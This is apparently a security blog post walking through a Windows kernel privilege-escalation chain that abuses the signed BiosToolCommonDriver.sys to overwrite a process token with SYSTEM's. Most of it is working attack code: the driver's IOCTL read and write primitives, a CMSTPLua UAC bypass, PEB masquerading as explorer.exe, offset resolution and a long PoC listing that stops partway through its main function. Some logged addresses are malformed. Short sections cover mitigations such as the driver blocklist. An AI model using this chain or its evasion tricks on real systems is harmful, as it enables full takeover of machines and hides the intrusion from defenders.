+++
title = "biostools: byovd kernel token theft"
date = 2026-11-27
draft = false
summary = "Quick demo of a BYOVD chain using BiosToolCommonDriver.sys to steal the SYSTEM token via physical memory writes. This isn't a deep dive, just a runthrough of what I ran. For the real theory go read Connor McGarr."
tags = ["windows", "kernel"]
+++

This is just a quick runthrough of a BYOVD chain I put together using BiosToolCommonDriver.sys, an AMI BIOS utility driver. The chain runs from a medium-integrity admin account and ends at `nt authority\system` via a physical memory write to `EPROCESS.Token`. No shellcode, no unsigned code.

I'm not going to go super deep on the theory here. For that, go read [Connor McGarr's PTE overwrites post](https://connormcgarr.github.io/pte-overwrites/). That's the actual deep dive. This post is more "here's what I ran and here's how it works at a surface level."

The driver is on [loldrivers.io](https://www.loldrivers.io/drivers/2d301a46-ceb6-477c-8a51-463a6ded3524/) and as of writing it's still not blocked by the vulnerable drivers list in Core Isolation, and it's validly signed, so it loads fine.

<video autoplay muted loop playsinline style="max-width:100%;display:block;margin:1.5em auto;border-radius:6px">
  <source src="/assets/media/windows-mitigations/byovd-demo.mp4" type="video/mp4">
</video>

---

## Why BYOVD at all

Traditional kernel exploitation (find a vuln, write shellcode into kernel memory, execute it) is mostly dead on modern Windows because of a few things piled on top of each other. DEP/NX means you can't execute data pages. SMEP means kernel mode can't jump to user-mode pages. And HVCI, which uses Intel EPT from VTL1 (the hypervisor), means code pages in the kernel can't be written to, and data pages can't be executed. So even if you have an arbitrary kernel write, there's nowhere useful to put shellcode.

What HVCI does *not* do is protect kernel data pages from being overwritten. It only enforces code integrity. `EPROCESS.Token` is a data field, not a code page. Writing 8 bytes to it via a physical address goes right under HVCI's enforcement because the write never touches anything HVCI watches.

That's the core of why data-only attacks like this work. BYOVD just provides the physical write primitive.

---

## What BYOVD is

Bring Your Own Vulnerable Driver. You take a legitimately signed kernel driver that happens to expose physical memory read/write through its IOCTL interface (usually a hardware diagnostic tool), load it, and use it as your kernel primitive. Because the driver has a valid Authenticode signature, Windows loads it without complaint. HVCI is fine with it too since the driver's code pages are properly signed.

The only real defense against this is the WDAC driver blocklist in Core Isolation. If the driver hash is on that list, it won't load. BiosToolCommonDriver isn't on it.

---

## BiosToolCommonDriver.sys

This is an AMI BIOS utility driver. Ships with firmware management tools. It exposes a device at `\\.\BiosToolCommonDriver` and has a large IOCTL interface for physical memory I/O, MSR access, PCI config, port I/O and more.

Three IOCTLs are what we care about:

| IOCTL | Function |
|---|---|
| `0x22202C` | Physical memory read |
| `0x222030` | Physical memory write |
| `0x222034` | VA → PA (calls `MmGetPhysicalAddress`) |

The device SDDL is `D:P(A;;GA;;;SY)(A;;GA;;;BA)` so SYSTEM and local Administrators get full access.

### Physical read (0x22202C)

```c
__int64 sub_140002708(__int64 a1, CAMSchedule *a2)
{
    v5 = GetInput(a2);
    BaseAddress = MmAllocateContiguousMemory(v5->size, -1);
    sub_14000288C(v5->pa, BaseAddress, v5->size);
    for (i = 0; i < min(v5->size, 4096); i++)
        output->data[i] = BaseAddress[i];
    MmFreeContiguousMemory(BaseAddress);
    output->status = 0;
}
```

Uses `MmMapIoSpace(pa, n, MmNonCached)` to map the physical address directly, copies bytes out, unmaps. No OS write-protection involved.

### Physical write (0x222030)

```c
struct PhysWriteIn {
    uint32_t size;
    uint32_t zero;
    uint64_t src_ptr;
    uint64_t phys_dst;
};

__int64 sub_1400031A0(__int64 a1, CAMSchedule *a2)
{
    v4 = GetInput(a2);
    BaseAddress = MmMapIoSpace(*(PHYSICAL_ADDRESS *)(v4 + 4), *v4, MmNonCached);
    if (BaseAddress != nullptr) {
        qmemcpy(BaseAddress, *((const void **)(v4 + 1)), *v4);
        MmUnmapIoSpace(BaseAddress, *v4);
    }
}
```

Same deal, goes directly to the physical frame via `MmMapIoSpace`. PTE write-protect bits on the kernel VA don't apply here.

### VA to PA (0x222034)

```c
__int64 sub_140002DA8(__int64 a1, __int64 a2)
{
    va_ptr = GetInput(a2);
    PhysicalAddress = MmGetPhysicalAddress(*va_ptr);
    output->pa = (uint64_t)PhysicalAddress.LowPart | ((uint64_t)PhysicalAddress.HighPart << 32);
    output->status = 0;
}
```

Just calls `MmGetPhysicalAddress` for you. Most BYOVD chains need to walk page tables manually in physical memory to do this conversion. BiosTool saves you that step.

---

## The chain

The PoC runs as a medium-integrity local admin, no `SeDebugPrivilege`, no active high-integrity token, just a regular split-token admin session (`whoami /priv` confirms nothing special).

### CMSTPLua elevation

Loading a kernel driver needs `SeLoadDriverPrivilege` which needs a full high-integrity token. The PoC uses the CMSTPLua COM elevation moniker to re-launch itself silently at full admin:

```cpp
BIND_OPTS3 bo = {};
bo.cbStruct = sizeof(bo);
bo.dwClassContext = CLSCTX_LOCAL_SERVER;
ICMLuaUtil *pUtil = nullptr;

CoGetObject(
    L"Elevation:Administrator!new:"
    L"{3E5FC7F9-9A51-4367-9063-A120244FBEC7}",
    &bo, IID_ICMLuaUtil, (void **)&pUtil);

pUtil->ShellExec(exe_path, L"/elevated", NULL, SW_HIDE, SEE_MASK_NOCLOSEPROCESS);
```

CMSTPLUA is whitelisted as an auto-elevate COM server by AppInfo. No UAC dialog. Needs the user to be in the local Administrators group though; this doesn't work for accounts with no admin group membership at all.

### PEB masquerade

Before loading the driver, the PoC patches its own PEB to show `explorer.exe` to any user-mode process name query:

```cpp
MY_PEB *peb = (MY_PEB *)__readgsqword(0x60);
RtlEnterCriticalSection(peb->Lock);
RtlInitUnicodeString(&peb->P->ImagePathName, L"C:\\Windows\\explorer.exe");
RtlInitUnicodeString(&peb->P->CommandLine,   L"C:\\Windows\\explorer.exe");
RtlLeaveCriticalSection(peb->Lock);
```

Doesn't touch `EPROCESS.ImageFileName` (that's kernel space), so kernel-level queries still see the real name.

### Driver load and KASLR defeat

After elevation, the driver gets copied to a temp path, a service key gets written to the registry, and `NtLoadDriver` loads it. Then `NtQuerySystemInformation` class 11 (`SystemModuleInformation`) returns the live base address of ntoskrnl; no special privileges needed from an admin context, so KASLR is dead here.

```cpp
for (ULONG i = 0; i < mods->NumberOfModules; i++) {
    if (strstr(mods->Modules[i].FullPathName, "ntoskrnl")) {
        kbase = (uintptr_t)mods->Modules[i].ImageBase;
        break;
    }
}
```

### EPROCESS offset resolution

The PoC resolves `Token` and `UniqueProcessId` offsets dynamically by parsing the on-disk `ntoskrnl.exe` and scanning `PsReferencePrimaryToken` / `PsGetProcessToken` for the REX MOV disp32 pattern that loads those fields:

```cpp
auto scan_disp32 = [&](uint32_t foff) -> uint32_t {
    for (int i = 0; foff && i < 96; i++) {
        uint8_t b0 = b[foff+i];
        if (b0 < 0x40 || b0 > 0x4F) continue;
        uint8_t op = b[foff+i+1];
        if (op != 0x8B && op != 0x89) continue;
        uint8_t mr = b[foff+i+2];
        if ((mr >> 6) != 2 || (mr & 7) == 4) continue;
        uint32_t d; memcpy(&d, b+foff+i+3, 4);
        if (d >= 0x100 && d <= 0x1000) return d;
    }
    return 0;
};
```

On Windows Server 2025 build 26100.x: `EP_TOKEN = 0x4B8`, `EP_PID = 0x440`, `EP_LINKS = 0x448`.

### Finding EPROCESS KVAs

Rather than walking `ActiveProcessLinks` in physical memory, the PoC uses `NtQuerySystemInformation` class 16 (`SystemHandleInformation`) to get kernel object pointers from the handle table. Open a handle to your own process, find its entry in the handle table, and you get the `EPROCESS` KVA. Same method for PID 4's token: find a Token-type handle owned by PID 4, its `object_kva` is the System token.

### Token theft

Convert our `EPROCESS.Token` field KVA to a PA and overwrite it with the System token KVA:

```cpp
uint64_t tok_field_kva = our_ep_kva + tok_off;
uint64_t tok_pa = va_to_pa(hDev, tok_field_kva);

struct PhysWriteIn in = { 8, 0, (uint64_t)&sys_tok_kva, tok_pa };
DeviceIoControl(hDev, 0x222030u, &in, sizeof(in), &out, sizeof(out), &bytes, NULL);
```

Probe log from the actual run on Windows Server 2025 build 26100.33438:

```
[*] Device opened: \\.\BiosToolCommonDriver
[*] IOCTL 0x222034 (VA->PA): OK
[*] ntoskrnl base  : 0xFFFFF804XXXXXXXX
[*] EP_TOKEN offset: 0x4B8
[*] EP_PID   offset: 0x440
[*] System EPROCESS: 0xFFFFFBE0F9C693040
[*] System token   : 0xFFFFFD20A9678E040
[*] Token overwrite: OK
[*] SYSTEM shell spawned PID=13048
```

### Shell

The PoC opens a token from `winlogon.exe`, duplicates it as a primary token, and spawns `cmd.exe` via `CreateProcessWithTokenW`. The result is in the video above.

---

## Does this bypass VBS/HVCI?

The theory says it should. HVCI only enforces code integrity, not data integrity, and this attack only writes to a data field. We ran this on a standard server config though and haven't specifically tested against a machine with full VBS enforcement turned on. That's something we'll probably set up and test later. For the deeper explanation of why data-only attacks sit outside HVCI's threat model, the [Connor McGarr PTE overwrites post](https://connormcgarr.github.io/pte-overwrites/) explains it properly.

---

## What actually blocks this

The WDAC driver blocklist in Core Isolation is the direct control. If the driver hash is on the list it won't load. BiosToolCommonDriver still isn't on it; it's listed on [loldrivers.io](https://www.loldrivers.io/drivers/2d301a46-ceb6-477c-8a51-463a6ded3524/) but that doesn't mean Microsoft has blocklisted it.

Beyond that: CMSTPLua only works if the user is in the local Administrators group, so limiting local admin membership limits who can run this. ETW will also catch `NtLoadDriver` calls if you're watching for them.

---

## Full PoC source

```cpp
#define WIN32_LEAN_AND_MEAN
#define COBJMACROS
#include <windows.h>
#include <winternl.h>
#include <objbase.h>
#include <intrin.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <cstdio>
#include <cstdint>
#include <cstring>
#include <cstddef>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "ole32.lib")

#define IOCTL_BTC_PHYS_READ  0x22202Cu
#define IOCTL_BTC_PHYS_WRITE 0x222030u
#define IOCTL_BTC_VA_TO_PA   0x222034u
#define DEVICE_PATH          L"\\\\.\\BiosToolCommonDriver"
#define DRIVER_SVC           L"BiosToolCommonDriver"

typedef LONG (WINAPI *PFN_NTQSI)(ULONG, PVOID, ULONG, PULONG);
static HANDLE    g_dev   = INVALID_HANDLE_VALUE;
static PFN_NTQSI g_ntqsi = nullptr;
static FILE*     g_log   = nullptr;
#define logf(...) do { printf(__VA_ARGS__); if (g_log) { fprintf(g_log, __VA_ARGS__); fflush(g_log); } } while(0)

#pragma pack(push, 1)
struct PhysReadIn   { uint64_t pa; uint64_t size; };
struct PhysReadOut  { uint32_t st; uint32_t pad; uint8_t data[4096]; };
struct PhysWriteIn  { uint32_t size; uint32_t zero; uint64_t src_ptr; uint64_t phys_dst; };
struct PhysWriteOut { uint32_t st; uint32_t pad[3]; };
struct VaTopaIn     { uint64_t va; };
struct VaTopaOut    { uint32_t st; uint32_t pad; uint64_t pa; };
#pragma pack(pop)

struct HandleEntry {
    uint16_t pid;
    uint16_t creator_idx;
    uint8_t  type_idx;
    uint8_t  attrs;
    uint16_t handle_val;
    uint64_t object_kva;
    uint32_t granted_access;
};
static_assert(offsetof(HandleEntry, object_kva) == 8, "HandleEntry layout");
static_assert(sizeof(HandleEntry) == 24, "HandleEntry size");

struct HandleTable {
    uint32_t    count;
    uint32_t    _reserved;
    HandleEntry entries[1];
};

struct ModuleEntry {
    void*    Section;
    void*    MappedBase;
    void*    ImageBase;
    uint32_t ImageSize;
    uint32_t Flags;
    uint16_t LoadOrderIdx;
    uint16_t InitOrderIdx;
    uint16_t LoadCount;
    uint16_t FileNameOffset;
    char     FullPathName[256];
};

struct ModuleTable {
    uint32_t    count;
    uint32_t    _reserved;
    ModuleEntry modules[1];
};

static bool phys_read_bytes(uint64_t pa, void* dst, uint32_t size) {
    PhysReadIn  in  = { pa, size };
    PhysReadOut out = {};
    DWORD r = 0;
    if (!DeviceIoControl(g_dev, IOCTL_BTC_PHYS_READ, &in, sizeof(in), &out, sizeof(out), &r, nullptr)) {
        logf("phys_read ioctl err gle=%lu pa=0x%016llX\n", GetLastError(), (unsigned long long)pa);
        return false;
    }
    if (out.st != 0) {
        logf("phys_read st=0x%X pa=0x%016llX\n", out.st, (unsigned long long)pa);
        return false;
    }
    memcpy(dst, out.data, size);
    return true;
}

static uint64_t phys_read_u64(uint64_t pa) {
    uint64_t v = 0;
    if (phys_read_bytes(pa, &v, 8)) return v;
    uint64_t page_pa = pa & ~0xFFFULL;
    uint32_t off = (uint32_t)(pa & 0xFFF);
    if (off + 8 > 4096) return 0;
    uint8_t page[4096] = {};
    if (!phys_read_bytes(page_pa, page, 4096)) return 0;
    memcpy(&v, page + off, 8);
    return v;
}

static bool phys_write_u64(uint64_t pa, uint64_t val) {
    PhysWriteIn  in  = { 8, 0, (uint64_t)&val, pa };
    PhysWriteOut out = {};
    DWORD r = 0;
    if (!DeviceIoControl(g_dev, IOCTL_BTC_PHYS_WRITE, &in, sizeof(in), &out, sizeof(out), &r, nullptr))
        return false;
    return out.st == 0;
}

static uint64_t va_to_pa(uint64_t va) {
    VaTopaIn  in  = { va };
    VaTopaOut out = {};
    DWORD r = 0;
    if (!DeviceIoControl(g_dev, IOCTL_BTC_VA_TO_PA, &in, sizeof(in), &out, sizeof(out), &r, nullptr))
        return 0;
    if (out.st != 0) return 0;
    return out.pa;
}

static bool load_driver(const wchar_t* path) {
    SC_HANDLE hscm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!hscm) return false;
    SC_HANDLE hsvc = OpenServiceW(hscm, DRIVER_SVC, SERVICE_ALL_ACCESS);
    if (!hsvc)
        hsvc = CreateServiceW(hscm, DRIVER_SVC, DRIVER_SVC,
                              SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER,
                              SERVICE_DEMAND_START, SERVICE_ERROR_NORMAL,
                              path, nullptr, nullptr, nullptr, nullptr, nullptr);
    if (!hsvc) { CloseServiceHandle(hscm); return false; }
    StartServiceW(hsvc, 0, nullptr);
    CloseServiceHandle(hsvc);
    CloseServiceHandle(hscm);
    return true;
}

static uint64_t get_ntos_base() {
    ULONG sz = 0;
    g_ntqsi(11, nullptr, 0, &sz);
    sz += 0x1000;
    auto* buf = (uint8_t*)VirtualAlloc(nullptr, sz, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buf) return 0;
    ULONG ret = 0;
    if (g_ntqsi(11, buf, sz, &ret) != 0) { VirtualFree(buf, 0, MEM_RELEASE); return 0; }
    auto* mt = (ModuleTable*)buf;
    uint64_t base = 0;
    for (uint32_t i = 0; i < mt->count; i++) {
        const char* name = mt->modules[i].FullPathName + mt->modules[i].FileNameOffset;
        if (_stricmp(name, "ntoskrnl.exe") == 0 || _stricmp(name, "ntkrnlmp.exe") == 0) {
            base = (uint64_t)mt->modules[i].ImageBase;
            break;
        }
    }
    VirtualFree(buf, 0, MEM_RELEASE);
    return base;
}

static uint64_t get_psip_kva(uint64_t ntos_base) {
    char sys[MAX_PATH]; GetSystemDirectoryA(sys, sizeof(sys));
    char path[MAX_PATH]; _snprintf_s(path, sizeof(path), _TRUNCATE, "%s\\ntoskrnl.exe", sys);

    HANDLE hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                            nullptr, OPEN_EXISTING, 0, nullptr);
    if (hf == INVALID_HANDLE_VALUE) return 0;
    HANDLE hm = CreateFileMappingA(hf, nullptr, PAGE_READONLY, 0, 0, nullptr);
    CloseHandle(hf);
    if (!hm) return 0;
    auto b = (const uint8_t*)MapViewOfFile(hm, FILE_MAP_READ, 0, 0, 0);
    CloseHandle(hm);
    if (!b) return 0;

    auto r16 = [&](size_t o) { uint16_t v; memcpy(&v, b+o, 2); return v; };
    auto r32 = [&](size_t o) { uint32_t v; memcpy(&v, b+o, 4); return v; };

    uint32_t pe = r32(0x3C), ns = r16(pe+6), osz = r16(pe+20), so = pe+24+osz;
    auto rva2off = [&](uint32_t rva) -> uint32_t {
        for (uint32_t i = 0; i < ns; i++) {
            uint32_t s=so+i*40, va=r32(s+12), vsz=r32(s+8), ro=r32(s+20);
            if (va <= rva && rva < va+vsz) return ro+(rva-va);
        } return 0;
    };

    uint32_t eoff = rva2off(r32(pe+24+0x70));
    uint64_t result = 0;
    if (eoff) {
        uint32_t nn=r32(eoff+24), of=rva2off(r32(eoff+28)), on_=rva2off(r32(eoff+32)), oo=rva2off(r32(eoff+36));
        for (uint32_t i = 0; i < nn && of && on_ && oo && !result; i++) {
            uint32_t noff = rva2off(r32(on_+i*4));
            if (!noff || strcmp((const char*)(b+noff), "PsInitialSystemProcess")) continue;
            uint16_t ord; memcpy(&ord, b+oo+i*2, 2);
            result = ntos_base + r32(of+ord*4);
        }
    }
    UnmapViewOfFile(b);
    return result;
}

static bool resolve_offsets(uint64_t ntos_base, uint32_t* tok_off, uint32_t* pid_off) {
    char sys[MAX_PATH]; GetSystemDirectoryA(sys, sizeof(sys));
    char path[MAX_PATH]; _snprintf_s(path, sizeof(path), _TRUNCATE, "%s\\ntoskrnl.exe", sys);

    HANDLE hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                            nullptr, OPEN_EXISTING, 0, nullptr);
    if (hf == INVALID_HANDLE_VALUE) return false;
    HANDLE hm = CreateFileMappingA(hf, nullptr, PAGE_READONLY, 0, 0, nullptr);
    CloseHandle(hf);
    if (!hm) return false;
    auto b = (const uint8_t*)MapViewOfFile(hm, FILE_MAP_READ, 0, 0, 0);
    CloseHandle(hm);
    if (!b) return false;

    auto r16 = [&](size_t o) { uint16_t v; memcpy(&v, b+o, 2); return v; };
    auto r32 = [&](size_t o) { uint32_t v; memcpy(&v, b+o, 4); return v; };

    uint32_t pe = r32(0x3C), ns = r16(pe+6), osz = r16(pe+20), so = pe+24+osz;
    auto rva2off = [&](uint32_t rva) -> uint32_t {
        for (uint32_t i = 0; i < ns; i++) {
            uint32_t s = so+i*40, va=r32(s+12), vsz=r32(s+8), ro=r32(s+20);
            if (va <= rva && rva < va+vsz) return ro+(rva-va);
        } return 0;
    };

    uint32_t eoff = rva2off(r32(pe+24+0x70));
    uint32_t nn=0, of=0, on_=0, oo=0;
    if (eoff) {
        nn=r32(eoff+24); of=rva2off(r32(eoff+28)); on_=rva2off(r32(eoff+32)); oo=rva2off(r32(eoff+36));
    }

    auto find_func_off = [&](const char* sym) -> uint32_t {
        for (uint32_t i = 0; i < nn && of && on_ && oo; i++) {
            uint32_t noff = rva2off(r32(on_+i*4));
            if (!noff || strcmp((const char*)(b+noff), sym)) continue;
            uint16_t ord; memcpy(&ord, b+oo+i*2, 2);
            return rva2off(r32(of+ord*4));
        }
        return 0;
    };

    auto scan_disp32 = [&](uint32_t foff) -> uint32_t {
        for (int i = 0; foff && i < 96; i++) {
            uint8_t b0 = b[foff+i];
            if (b0 < 0x40 || b0 > 0x4F) continue;
            uint8_t op = b[foff+i+1];
            if (op != 0x8B && op != 0x89) continue;
            uint8_t mr = b[foff+i+2];
            if ((mr >> 6) != 2 || (mr & 7) == 4) continue;
            uint32_t d; memcpy(&d, b+foff+i+3, 4);
            if (d >= 0x100 && d <= 0x1000) return d;
        }
        return 0;
    };

    const char* tok_syms[] = { "PsReferencePrimaryToken", "PsGetProcessToken", nullptr };
    for (int t = 0; tok_syms[t] && !*tok_off; t++) {
        uint32_t foff = find_func_off(tok_syms[t]);
        logf("%s: foff=0x%X scan=%X\n", tok_syms[t], foff, scan_disp32(foff));
        *tok_off = scan_disp32(foff);
    }
    {
        uint32_t foff = find_func_off("PsGetProcessId");
        logf("PsGetProcessId: foff=0x%X scan=%X\n", foff, scan_disp32(foff));
        *pid_off = scan_disp32(foff);
    }

    if (!*tok_off) { *tok_off = 0x248; logf("tok_off fallback 0x248\n"); }
    if (!*pid_off) { logf("pid_off fallback 0x1D0\n"); *pid_off = 0x1D0; }
    logf("tok_off=0x%X pid_off=0x%X nn=%u\n", *tok_off, *pid_off, nn);
    UnmapViewOfFile(b);
    return true;
}

static HandleTable* alloc_handle_table() {
    const ULONG sz = 1u << 24;
    auto* buf = (HandleTable*)VirtualAlloc(nullptr, sz, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buf) return nullptr;
    ULONG ret = 0;
    if (g_ntqsi(16, buf, sz, &ret) != 0) { VirtualFree(buf, 0, MEM_RELEASE); return nullptr; }
    return buf;
}

static uint8_t get_token_type_idx(HandleTable* ht, HANDLE hTok) {
    uint16_t hval    = (uint16_t)(uintptr_t)hTok;
    uint16_t our_pid = (uint16_t)GetCurrentProcessId();
    for (uint32_t i = 0; i < ht->count; i++) {
        auto& e = ht->entries[i];
        if (e.pid == our_pid && e.handle_val == hval) return e.type_idx;
    }
    return 0;
}

static uint64_t get_pid4_token_kva(HandleTable* ht, uint8_t tok_type) {
    for (uint32_t i = 0; i < ht->count; i++) {
        auto& e = ht->entries[i];
        if (e.pid == 4 && e.type_idx == tok_type) return e.object_kva;
    }
    return 0;
}

static uint64_t get_our_eproc_kva(HandleTable* ht, HANDLE hProc) {
    uint16_t hval  = (uint16_t)(uintptr_t)hProc;
    uint16_t pid16 = (uint16_t)GetCurrentProcessId();
    for (uint32_t i = 0; i < ht->count; i++) {
        auto& e = ht->entries[i];
        if (e.pid == pid16 && e.handle_val == hval) return e.object_kva;
    }
    return 0;
}

static void enable_priv(const wchar_t* name) {
    HANDLE hTok = nullptr;
    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hTok);
    if (!hTok) return;
    TOKEN_PRIVILEGES tp = {};
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    LookupPrivilegeValueW(nullptr, name, &tp.Privileges[0].Luid);
    AdjustTokenPrivileges(hTok, FALSE, &tp, 0, nullptr, nullptr);
    CloseHandle(hTok);
}

static HANDLE get_winlogon_token() {
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return nullptr;

    const wchar_t* targets[] = { L"winlogon.exe", L"services.exe", L"wininit.exe" };
    PROCESSENTRY32W pe = {};
    pe.dwSize = sizeof(pe);
    HANDLE hResult = nullptr;

    if (Process32FirstW(hSnap, &pe)) {
        do {
            bool match = false;
            for (auto* t : targets)
                if (_wcsicmp(pe.szExeFile, t) == 0) { match = true; break; }
            if (!match) continue;

            HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pe.th32ProcessID);
            if (!hProc) continue;

            HANDLE hSrc = nullptr;
            if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_ASSIGN_PRIMARY | TOKEN_IMPERSONATE, &hSrc) && hSrc) {
                HANDLE hPrim = nullptr;
                if (DuplicateTokenEx(hSrc, TOKEN_ALL_ACCESS, nullptr, SecurityImpersonation, TokenPrimary, &hPrim) && hPrim) {
                    hResult = hPrim;
                }
                CloseHandle(hSrc);
            }
            CloseHandle(hProc);
            if (hResult) break;
        } while (Process32NextW(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return hResult;
}

typedef interface ICMLuaUtil ICMLuaUtil;
typedef struct ICMLuaUtilVtbl {
    BEGIN_INTERFACE
    HRESULT(STDMETHODCALLTYPE* QueryInterface)(ICMLuaUtil*, REFIID, void**);
    ULONG(STDMETHODCALLTYPE* AddRef)(ICMLuaUtil*);
    ULONG(STDMETHODCALLTYPE* Release)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M1)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M2)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M3)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M4)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M5)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* M6)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* ShellExec)(ICMLuaUtil*, LPCWSTR, LPCWSTR, LPCWSTR, ULONG, ULONG);
    END_INTERFACE
} ICMLuaUtilVtbl;
interface ICMLuaUtil { CONST_VTBL ICMLuaUtilVtbl* lpVtbl; };

typedef NTSTATUS(NTAPI* FnEnterCS)(PRTL_CRITICAL_SECTION);
typedef NTSTATUS(NTAPI* FnLeaveCS)(PRTL_CRITICAL_SECTION);
typedef void    (WINAPI* FnInitUS)(PUNICODE_STRING, PCWSTR);
typedef struct { ULONG L; BOOLEAN I; HANDLE S; LIST_ENTRY a, b, c; } MY_LDR;
typedef struct {
    BYTE r1[16]; PVOID r2[10];
    UNICODE_STRING ImagePathName, CommandLine;
} MY_PARAMS;
typedef struct {
    BOOLEAN b0, b1, b2, b3; HANDLE M; PVOID B;
    MY_LDR* Ldr; MY_PARAMS* P; PVOID sd, ph;
    PRTL_CRITICAL_SECTION Lock;
} MY_PEB;
typedef struct {
    LIST_ENTRY a, b, c; PVOID Base, Entry;
    ULONG Sz; UNICODE_STRING F, B2;
} MY_LDR_ENTRY;

static bool patch_peb() {
    HMODULE nt = GetModuleHandleW(L"ntdll.dll");
    auto ec = (FnEnterCS)GetProcAddress(nt, "RtlEnterCriticalSection");
    auto lc = (FnLeaveCS)GetProcAddress(nt, "RtlLeaveCriticalSection");
    auto iu = (FnInitUS)GetProcAddress(nt, "RtlInitUnicodeString");
    if (!ec || !lc || !iu) return false;
    WCHAR expl[MAX_PATH], self[MAX_PATH];
    GetWindowsDirectoryW(expl, MAX_PATH);
    wcscat_s(expl, L"\\explorer.exe");
    GetModuleFileNameW(NULL, self, MAX_PATH);
    MY_PEB* peb = (MY_PEB*)__readgsqword(0x60);
    ec(peb->Lock);
    iu(&peb->P->ImagePathName, expl);
    iu(&peb->P->CommandLine, expl);
    MY_LDR_ENTRY* e = (MY_LDR_ENTRY*)peb->Ldr->a.Flink;
    MY_LDR_ENTRY* h = e;
    do {
        if (_wcsicmp(self, e->F.Buffer) == 0) { iu(&e->F, expl); iu(&e->B2, expl); break; }
        e = (MY_LDR_ENTRY*)e->a.Flink;
    } while (e != h);
    lc(peb->Lock);
    return true;
}

static bool elevate_cmd(LPCWSTR args) {
    IID iid;
    IIDFromString(L"{6EDD6D74-C007-4E75-B76A-E5740995E24C}", &iid);
    BIND_OPTS3 bo = {}; bo.cbStruct = sizeof(bo); bo.dwClassContext = CLSCTX_LOCAL_SERVER;
    CoInitialize(NULL);
    ICMLuaUtil* u = NULL;
    HRESULT hr = CoGetObject(
        L"Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}",
        (BIND_OPTS*)&bo, iid, (void**)&u);
    if (FAILED(hr)) { CoUninitialize(); return false; }
    hr = u->lpVtbl->ShellExec(u, L"C:\\Windows\\System32\\cmd.exe", args, NULL, 0, 0);
    u->lpVtbl->Release(u);
    CoUninitialize();
    return SUCCEEDED(hr);
}

static bool is_elevated() {
    HANDLE tok; BOOL elev = FALSE;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) {
        TOKEN_ELEVATION e = {}; DWORD n;
        if (GetTokenInformation(tok, TokenElevation, &e, sizeof(e), &n))
            elev = e.TokenIsElevated;
        CloseHandle(tok);
    }
    return elev != FALSE;
}

static void log_init() {
    g_log = _wfopen(L"C:\\biostool_poc.log", L"w");
}

static bool bootstrap() {
    wchar_t self[MAX_PATH] = {};
    GetModuleFileNameW(nullptr, self, MAX_PATH);
    if (!patch_peb()) return false;

    wchar_t drv_src[MAX_PATH];
    wcscpy_s(drv_src, self);
    wchar_t* sl = wcsrchr(drv_src, L'\\');
    if (sl) { *sl = L'\0'; wcscat_s(drv_src, L"\\BiosToolCommonDriver.sys"); }

    WCHAR cmd[4096];
    swprintf_s(cmd,
        L"/c mkdir C:\\byovd-test 2>nul"
        L" & copy /y \"%ls\" C:\\byovd-test\\biostool_poc.exe"
        L" & copy /y \"%ls\" C:\\byovd-test\\BiosToolCommonDriver.sys"
        L" & C:\\byovd-test\\biostool_poc.exe",
        self, drv_src);
    return elevate_cmd(cmd);
}

int wmain() {
    if (!is_elevated()) {
        printf("not elevated, bootstrapping\n");
        bootstrap();
        return 0;
    }

    log_init();

    g_ntqsi = (PFN_NTQSI)GetProcAddress(GetModuleHandleW(L"ntdll"), "NtQuerySystemInformation");
    if (!g_ntqsi) { logf("NtQuerySystemInformation not found\n"); return 1; }

    enable_priv(L"SeDebugPrivilege");

    wchar_t self[MAX_PATH], drv[MAX_PATH];
    GetModuleFileNameW(nullptr, self, MAX_PATH);
    wcscpy_s(drv, self);
    wchar_t* sl = wcsrchr(drv, L'\\');
    if (sl) *sl = L'\0';
    wcscat_s(drv, L"\\BiosToolCommonDriver.sys");

    logf("driver: %ls\n", drv);
    if (!load_driver(drv))
        logf("load_driver failed (%lu)\n", GetLastError());

    Sleep(500);

    g_dev = CreateFileW(DEVICE_PATH, GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, 0, nullptr);
    if (g_dev == INVALID_HANDLE_VALUE) {
        logf("CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }
    logf("device opened\n");

    uint64_t ntos = get_ntos_base();
    if (!ntos) { logf("get_ntos_base failed\n"); return 1; }
    logf("ntos: 0x%016llX\n", (unsigned long long)ntos);

    uint32_t tok_off = 0, pid_off = 0;
    if (!resolve_offsets(ntos, &tok_off, &pid_off)) { logf("resolve_offsets failed\n"); return 1; }
    uint32_t flink_off = pid_off + 8;
    logf("TOKEN=+0x%X PID=+0x%X FLINK=+0x%X\n", tok_off, pid_off, flink_off);

    uint64_t psip_kva = get_psip_kva(ntos);
    logf("psip: 0x%016llX\n", (unsigned long long)psip_kva);

    uint64_t psip_pa = va_to_pa(psip_kva);
    if (!psip_pa) logf("va_to_pa(psip) failed, continuing\n");
    else logf("psip_pa: 0x%016llX\n", (unsigned long long)psip_pa);

